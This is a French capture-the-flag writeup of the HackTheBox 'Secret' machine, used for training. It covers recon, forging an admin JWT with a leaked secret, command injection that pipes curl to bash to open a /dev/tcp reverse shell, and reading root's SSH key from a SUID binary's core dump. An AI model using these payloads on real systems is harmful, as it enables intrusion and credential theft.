---
description: >-
  Secret HackTheBox Easy Linux machine writeup covering privilege escalation, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Secret HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/408" %}

{% hint style="warning" %}
**Skills**:

* Code Analysis
* Abusing an API
* Json Web Tokens (JWT)
* Abusing/Leveraging Core Dump \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1227).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1228).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.120 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1229).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (80,22,3000)

<figure><img src="../../../.gitbook/assets/image (1230).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,22,3000 10.10.11.120 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1231).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/image (1232).png" alt="" width="563"><figcaption></figcaption></figure>

> **Observation** : Le même site web est accessible sur les ports 80 et 3000.

<figure><img src="../../../.gitbook/assets/image (1233).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1234).png" alt=""><figcaption></figcaption></figure>

**Recherche de répertoires :**

Nous utilisons Gobuster pour rechercher des répertoires sur le site:

```bash
gobuster dir -u http://secret.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (1235).png" alt=""><figcaption></figcaption></figure>

## Enregistrement d'un utilisateur API

Dans la section "docs", nous trouvons des instructions pour enregistrer un utilisateur. Exemple pour l’utilisateur "jordan" :

<figure><img src="../../../.gitbook/assets/image (1236).png" alt=""><figcaption></figcaption></figure>

```json
curl -s -X POST http://secret.htb:3000/api/user/register -H "Content-Type: application/json" -d '{
    "name": "jordan",
    "email": "jordan@htb.com",
    "password": "jordan"
}' ; echo
```

<figure><img src="../../../.gitbook/assets/image (1237).png" alt=""><figcaption></figcaption></figure>

## Authentification API

Pour se connecter :

```json
curl -s -X POST http://secret.htb:3000/api/user/login -H "Content-Type: application/json" -d '{
    "email": "jordan@htb.com",
    "password": "jordan"
}' ; echo
```

Cela nous retourne un token d'authentification (`auth-token`).

`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoiam9yZGFuIiwiZW1haWwiOiJqb3JkYW5AaHRiLmNvbSIsImlhdCI6MTczMDI3ODEyM30.z6quBZ6bTMSrkl7NxIfLEL0gUw6Wjvm3HWdnlhZBUoQ`

<figure><img src="../../../.gitbook/assets/image (1239).png" alt=""><figcaption></figcaption></figure>

### Vérification du Json Body par défaut

<figure><img src="../../../.gitbook/assets/image (1240).png" alt="" width="563"><figcaption></figcaption></figure>

`email: "root@dasith.works"`

`password: "Kekc8swFgD6zU"`

<figure><img src="../../../.gitbook/assets/image (1241).png" alt=""><figcaption></figcaption></figure>

### Vérification vulnérabilité [JSON Web Token](../../../web-vulnerabilities/json-web-token-jwt-attack/)

Utilisez un site pour décoder le JWT afin de lire et manipuler son contenu.

> **Note** : Le token JWT devrait être invalide. En modifiant les champs "name" et "email" pour ceux d’un administrateur :

{% embed url="https://jwt.io/" %}

<figure><img src="../../../.gitbook/assets/image (1242).png" alt=""><figcaption></figcaption></figure>

`"name": "theadmin",`

`"email": "root@dasith.works",`

`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.yn6hXmpBxrfb5TMDY4_6zirckzlhnQP_L_YWb4wL2Ug`

<figure><img src="../../../.gitbook/assets/image (1243).png" alt=""><figcaption></figcaption></figure>

### Tentative d'accès à une API privée:

Essai de connexion à une API privée en utilisant le JWT modifié :

{% code overflow="wrap" %}
```bash
curl -s -X GET "http://secret.htb:3000/api/priv" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.yn6hXmpBxrfb5TMDY4_6zirckzlhnQP_L_YWb4wL2Ug" | jq
```
{% endcode %}

Nous recevons un message "invalid token".

<figure><img src="../../../.gitbook/assets/{1D99F76B-6CBA-48D0-80E0-5D74C6B26617}.png" alt="" width="563"><figcaption></figcaption></figure>

Avec notre propre JWT, nous avons un accès en tant qu’utilisateur normal :

{% code overflow="wrap" %}
```bash
curl -s -X GET "http://secret.htb:3000/api/priv" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoiam9yZGFuIiwiZW1haWwiOiJqb3JkYW5AaHRiLmNvbSIsImlhdCI6MTczMDI3ODEyM30.z6quBZ6bTMSrkl7NxIfLEL0gUw6Wjvm3HWdnlhZBUoQ" | jq
```
{% endcode %}

Nous recevons un message "You are normal user".

<figure><img src="../../../.gitbook/assets/image (1245).png" alt=""><figcaption></figcaption></figure>

## Énumération des routes API avec Wfuzz

Utilisez Wfuzz pour explorer les routes disponibles :

{% code fullWidth="true" %}
```bash
wfuzz -c --hh=93 --hc 404 -t 200 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt http://secret.htb/api/FUZZ
```
{% endcode %}

Nouvelle découverte : la route `/api/logs`.

<figure><img src="../../../.gitbook/assets/image (1246).png" alt=""><figcaption></figcaption></figure>

## Analyse du code source

La page web offre une option pour télécharger le code source.

<figure><img src="../../../.gitbook/assets/{AA2DE895-8736-431D-9366-232BCBCEA8FC}.png" alt="" width="563"><figcaption></figcaption></figure>

> **Trouvailles** :

* Un fichier `.env` contenant un `token_secret` avec la valeur "secret".

<figure><img src="../../../.gitbook/assets/image (1248).png" alt=""><figcaption></figcaption></figure>

Un dossier `.git` avec un commit indiquant la suppression du fichier `.env`.

<figure><img src="../../../.gitbook/assets/image (1250).png" alt=""><figcaption></figcaption></figure>

L’ancien `token_secret` supprimé est retrouvé:

`gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE`

<figure><img src="../../../.gitbook/assets/image (1251).png" alt=""><figcaption></figcaption></figure>

Utilisez cet ancien `token_secret` pour signer un JWT avec les informations d'admin, et accédez à l'API privée :

`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.9YpH72pzpIjqRjc8EYBKhjLgmwjhetzpbDfVgXDzQi8`

<figure><img src="../../../.gitbook/assets/image (1252).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
curl -s -X GET "http://secret.htb:3000/api/priv" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.9YpH72pzpIjqRjc8EYBKhjLgmwjhetzpbDfVgXDzQi8" | jq
```
{% endcode %}

> **Résultat** : Message de bienvenue en tant qu'admin : "welcome back admin".

<figure><img src="../../../.gitbook/assets/image (1253).png" alt=""><figcaption></figcaption></figure>

Enfin, en exécutant la route `/api/logs`, le contenu suivant est affiché :

```json
"cmd": "git log --oneline undefined"
```

<figure><img src="../../../.gitbook/assets/image (1254).png" alt=""><figcaption></figcaption></figure>

En examinant le fichier `privitate.js` et en analysant le code, on constate que :

<figure><img src="../../../.gitbook/assets/image (2313).png" alt=""><figcaption></figcaption></figure>

## Vulnerability RCE:

{% hint style="info" %}
Ce code présente un problème de sécurité en raison de l'injection de commandes. Étant donné que `file` provient des paramètres de la requête et est inséré directement dans la commande du terminal, un utilisateur malveillant pourrait modifier `file` pour exécuter d'autres commandes. La fonction de cette route est d'exécuter la commande `git log --oneline [file]` sur le système, où `[file]` est un fichier spécifique demandé dans le paramètre de requête de la demande.
{% endhint %}

Voici un exemple de commande `curl` qui tente d’injecter `id`:

{% code overflow="wrap" %}
```bash
curl -s -X GET "http://secret.htb:3000/api/logs?file=/etc/passwd;id" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.9YpH72pzpIjqRjc8EYBKhjLgmwjhetzpbDfVgXDzQi8" | jq
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2315).png" alt=""><figcaption></figcaption></figure>

#### Nous allons exécuter un reverse shell :

1. Créez un fichier `index.html` sur notre machine et créez un serveur web avec le contenu suivant :

```html
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.6/4444 0>&1
```

2. Ensuite, mettez-vous à l'écoute sur le port 4444 :

```bash
nc -nlvp 4444
```

Exécutez une injection avec `curl` sur notre serveur web :

{% code overflow="wrap" %}
```bash
curl -s -X GET -G "http://secret.htb:3000/api/logs" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.9YpH72pzpIjqRjc8EYBKhjLgmwjhetzpbDfVgXDzQi8" --data-urlencode "file=/etc/passwd;curl 10.10.14.6 | bash" | jq
```
{% endcode %}

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2316).png" alt=""><figcaption></figcaption></figure></div>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2317).png" alt=""><figcaption></figcaption></figure>

**Traitement du terminal :**\
Une fois que vous avez accès au serveur Linux, voici les commandes à exécuter pour un traitement efficace dans le terminal :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### Cela permettra de travailler de manière beaucoup plus efficace et surtout plus confortable. <a href="#cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable" id="cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable"></a>

## Privilege Escalation (SUID)

Avec la commande suivante, nous recherchons si notre utilisateur **a des privilèges** SUID :

```bash
find / -perm -4000 2>/dev/null
```

Nous trouvons un fichier rare situé à `/opt/count`, dont le propriétaire est `root`.

<figure><img src="../../../.gitbook/assets/image (2319).png" alt=""><figcaption></figcaption></figure>

En exécutant ce binaire, il nous demande de fournir un fichier, puis il nous liste le nombre total de caractères, de mots et de lignes. Ce script va lire le contenu du fichier et ensuite afficher ses propriétés.

<figure><img src="../../../.gitbook/assets/image (2320).png" alt="" width="563"><figcaption></figcaption></figure>

### Core Dump Binaire

En examinant le code source, nous pouvons observer qu'un core dump est généré, stockant temporairement le contenu en cas d'erreur.

<figure><img src="../../../.gitbook/assets/image (2321).png" alt=""><figcaption></figcaption></figure>

Les erreurs sont enregistrées dans le répertoire `/var/crash`. Voici comment créer un core dump :

1.  **Entrer le nom du fichier ou du répertoire :**

    ```bash
    Enter source file/directory name: /root/.ssh/id_rsa
    ```

    _(Clé SSH root)_
2.  **Sauvegarder les résultats dans un fichier ?**

    ```css
    Save results to a file? [y/N]: ^Z
    ```

    _(Mettre en arrière-plan)_
3.  **Obtenir le PID :**

    ```bash
    ps
    ```

    _(Copier le PID)_
4.  **Tuer le processus :**

    ```bash
    kill -BUS 'PID'
    ```
5.  **Relancer le binaire :**

    ```bash
    fg
    ```
6.  **Vérifier le répertoire des core dumps :**

    ```bash
    ls -l /var/crash
    ```

    _(Un nouveau fichier apparaît : `_opt_count.1000.crash`)_

<figure><img src="../../../.gitbook/assets/image (2322).png" alt=""><figcaption></figcaption></figure>

Nous avons maintenant un core dump en base64 contenant la clé SSH de root.

<figure><img src="../../../.gitbook/assets/image (2323).png" alt=""><figcaption></figcaption></figure>

### Apport-umpack

Pour extraire les informations, nous allons utiliser `apport-unpack` :

```bash
apport-unpack /var/crash/_opt_count.1000.crash /tmp/ssh
```

Ensuite, nous allons lister le contenu du fichier dans `/tmp/ssh/coredump` à l'aide de `strings` :

<figure><img src="../../../.gitbook/assets/image (2324).png" alt=""><figcaption></figcaption></figure>

Nous trouvons ainsi la clé SSH root

<figure><img src="../../../.gitbook/assets/image (2325).png" alt=""><figcaption></figcaption></figure>

### Connexion SSH

Une fois que nous avons créé le fichier `id_rsa` avec les permissions 600, nous pouvons nous connecter via SSH :

```bash
ssh root@10.10.11.120 -i id_rsa
```

<figure><img src="../../../.gitbook/assets/image (2326).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (2327).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{7BF63289-F544-42DA-953D-EDB41888B53C}.png" alt="" width="529"><figcaption></figcaption></figure>
